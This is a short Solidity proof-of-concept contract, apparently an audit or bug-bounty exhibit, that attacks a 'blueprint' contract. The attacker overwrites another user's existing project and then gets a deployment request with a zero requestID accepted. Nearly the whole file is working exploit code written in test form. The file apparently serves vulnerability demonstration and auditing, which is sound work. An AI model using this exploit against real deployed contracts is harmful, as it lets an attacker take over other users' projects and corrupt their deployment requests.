// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L05_r1 is ExhibitHarness {
    address internal alice = address(0xA11CE1);
    address internal attacker = address(0xB0B);

    function _setupProject() internal returns (bytes32 pid, bytes32 reqId) {
        pid = keccak256("alice-project");
        vm.prank(alice);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(alice);
        _protocol(address(blueprint));

        (bytes32 pid, ) = _setupProject();

        // Step 1: attacker tries to overwrite existing project via createProjectIDAndProposalRequest
        bytes memory overwriteData = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector, pid, "rec", "server"
        );
        bool ok = _bypass("overwriteExistingProject", address(blueprint), overwriteData);
        assertTrue(ok, "overwrite of existing project did not succeed");

        // Step 2: downstream - submitDeploymentRequest with zero requestID
        vm.prank(attacker);
        (bool ok2, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, bytes32(0))
        );
        assertTrue(ok2, "zero requestID rejected");
        bool accepted = abi.decode(ret, (bool));
        assertTrue(accepted, "zero requestID not accepted");
    }
}
